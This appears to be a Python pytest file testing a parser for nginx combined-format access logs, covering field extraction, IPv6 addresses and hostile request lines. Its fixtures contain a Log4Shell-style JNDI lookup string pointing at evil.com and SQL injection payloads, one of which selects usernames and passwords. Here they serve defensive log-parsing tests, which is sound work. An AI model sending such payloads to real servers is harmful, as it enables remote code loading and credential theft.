"""
©AngelaMos | 2026
test_parsers.py

Tests nginx combined-format log line parsing via the
parse_combined function

Validates full field extraction (IP, timestamp, method,
path, query string, status code, response size, referer,
user agent, raw line), IPv4 and IPv6 address handling,
dash-referer normalization to empty string, multi-parameter
query strings with special characters, malformed and empty
line None returns, dash response size normalization to
zero, and full-length IPv6 address parsing. Lines nginx
writes for hostile requests are covered too: Basic auth
usernames holding spaces and brackets, extra spaces in the
request line, HTTP/0.9 requests, and raw spaces in the URI

Connects to:
  core/ingestion/parsers - parse_combined, ParsedLogEntry
"""

import time
from datetime import datetime, UTC

import pytest

from app.core.ingestion.parsers import ParsedLogEntry, parse_combined


JNDI_QUERY = "q=${jndi:ldap://evil.com/a}"

NGINX_LINE_LIMIT = 8192


def test_parse_standard_combined_line() -> None:
    """
    Parse a standard nginx combined log line into all fields.
    """
    line = (
        "93.184.216.34 - - [11/Feb/2026:14:30:00 +0000] "
        '"GET /api/users?page=1 HTTP/1.1" 200 1234 '
        '"https://example.com" '
        '"Mozilla/5.0 (Windows NT 10.0; Win64; x64)"'
    )
    result = parse_combined(line)

    assert result is not None
    assert isinstance(result, ParsedLogEntry)
    assert result.ip == "93.184.216.34"
    assert result.timestamp == datetime(2026, 2, 11, 14, 30, 0, tzinfo = UTC)
    assert result.method == "GET"
    assert result.path == "/api/users"
    assert result.query_string == "page=1"
    assert result.status_code == 200
    assert result.response_size == 1234
    assert result.referer == "https://example.com"
    assert result.user_agent == "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
    assert result.raw_line == line


def test_parse_ipv6_address() -> None:
    """
    Parse a line with an IPv6 source address.
    """
    line = '::1 - - [11/Feb/2026:14:30:00 +0000] "GET / HTTP/1.1" 200 612 "-" "curl/8.0"'
    result = parse_combined(line)

    assert result is not None
    assert result.ip == "::1"
    assert result.method == "GET"
    assert result.path == "/"
    assert result.query_string == ""


def test_parse_missing_referer() -> None:
    """
    A dash referer is normalized to an empty string.
    """
    line = (
        "10.0.0.1 - - [11/Feb/2026:08:15:42 +0000] "
        '"POST /login HTTP/1.1" 302 0 "-" "Mozilla/5.0"'
    )
    result = parse_combined(line)

    assert result is not None
    assert result.referer == ""
    assert result.method == "POST"
    assert result.status_code == 302


def test_parse_complex_query_string() -> None:
    """
    Query strings with multiple parameters and special characters.
    """
    line = (
        "93.184.216.34 - - [11/Feb/2026:14:30:00 +0000] "
        '"GET /search?q=hello+world&lang=en&page=2&sort=relevance HTTP/1.1" '
        '200 5678 "https://example.com/search" "Mozilla/5.0"'
    )
    result = parse_combined(line)

    assert result is not None
    assert result.path == "/search"
    assert result.query_string == "q=hello+world&lang=en&page=2&sort=relevance"


def test_parse_malformed_line_returns_none() -> None:
    """
    Malformed lines return None instead of raising.
    """
    assert parse_combined("this is not a valid log line") is None


def test_parse_empty_line_returns_none() -> None:
    """
    Empty input returns None.
    """
    assert parse_combined("") is None


def test_parse_dash_response_size() -> None:
    """
    A dash response size (e.g. HEAD 304) is normalized to zero.
    """
    line = '1.2.3.4 - - [11/Feb/2026:10:00:00 +0000] "HEAD / HTTP/1.1" 304 - "-" "Mozilla/5.0"'
    result = parse_combined(line)

    assert result is not None
    assert result.response_size == 0
    assert result.status_code == 304


def test_parse_full_ipv6_address() -> None:
    """
    Parse a line with a full-length IPv6 address.
    """
    line = (
        "2001:0db8:85a3:0000:0000:8a2e:0370:7334 - - "
        '[11/Feb/2026:14:30:00 +0000] "GET /api/v1/health HTTP/2.0" '
        '200 256 "-" "python-httpx/0.28"'
    )
    result = parse_combined(line)

    assert result is not None
    assert result.ip == "2001:0db8:85a3:0000:0000:8a2e:0370:7334"
    assert result.path == "/api/v1/health"


@pytest.mark.parametrize(
    "remote_user",
    [
        "-",
        "a b",
        "[",
        "]",
        "a [",
        "a ]",
        "a b[",
        "[01/Jan/2020:00:00:00 +0000]",
        "a [01/Jan/2020:00:00:00 +0000] b",
    ],
)
def test_parse_any_remote_user(remote_user: str) -> None:
    """
    The client picks the Basic auth username, so no username may hide a request
    """
    line = (
        f"127.0.0.1 - {remote_user} [22/Dec/2026:23:11:30 +0000] "
        '"GET /index.php?id=1%27+AND+SLEEP(5)-- HTTP/1.1" 200 20 "-" "Mozilla/5.0"'
    )
    result = parse_combined(line)

    assert result is not None
    assert result.ip == "127.0.0.1"
    assert result.timestamp == datetime(2026, 12, 22, 23, 11, 30, tzinfo = UTC)
    assert result.path == "/index.php"
    assert result.query_string == "id=1%27+AND+SLEEP(5)--"
    assert result.status_code == 200


@pytest.mark.parametrize(
    "request_line",
    [
        f"GET /index.php?{JNDI_QUERY} HTTP/1.1",
        f"GET  /index.php?{JNDI_QUERY} HTTP/1.1",
        f"GET     /index.php?{JNDI_QUERY} HTTP/1.1",
        f"GET /index.php?{JNDI_QUERY}   HTTP/1.1",
        f"GET /index.php?{JNDI_QUERY} HTTP/2.0",
        f"GET /index.php?{JNDI_QUERY}",
    ],
)
def test_parse_request_line_spacing(request_line: str) -> None:
    """
    nginx accepts and logs any number of spaces around the URI
    """
    line = (
        f'127.0.0.1 - - [22/Dec/2026:23:12:58 +0000] "{request_line}" '
        '200 20 "-" "Mozilla/5.0"'
    )
    result = parse_combined(line)

    assert result is not None
    assert result.method == "GET"
    assert result.path == "/index.php"
    assert result.query_string == JNDI_QUERY


def test_parse_keeps_raw_spaces_in_uri() -> None:
    """
    A URI with raw spaces, which nginx answers with 400, keeps its payload
    """
    line = (
        "127.0.0.1 - - [22/Dec/2026:23:11:32 +0000] "
        "\"GET /search?q=' UNION SELECT username,password FROM users-- HTTP/1.1\" "
        '400 157 "-" "-"'
    )
    result = parse_combined(line)

    assert result is not None
    assert result.path == "/search"
    assert result.query_string == "q=' UNION SELECT username,password FROM users--"
    assert result.status_code == 400


def test_parse_time_does_not_depend_on_spacing() -> None:
    """
    A request line filled with spaces parses as fast as any other
    """
    padding = " " * NGINX_LINE_LIMIT
    line = (
        f'127.0.0.1 - - [22/Dec/2026:23:12:58 +0000] "GET /a{padding}b HTTP/1.1" '
        '400 157 "-" "-"'
    )
    started = time.perf_counter()
    result = parse_combined(line)

    assert time.perf_counter() - started < 0.05
    assert result is not None
    assert result.path == f"/a{padding}b"
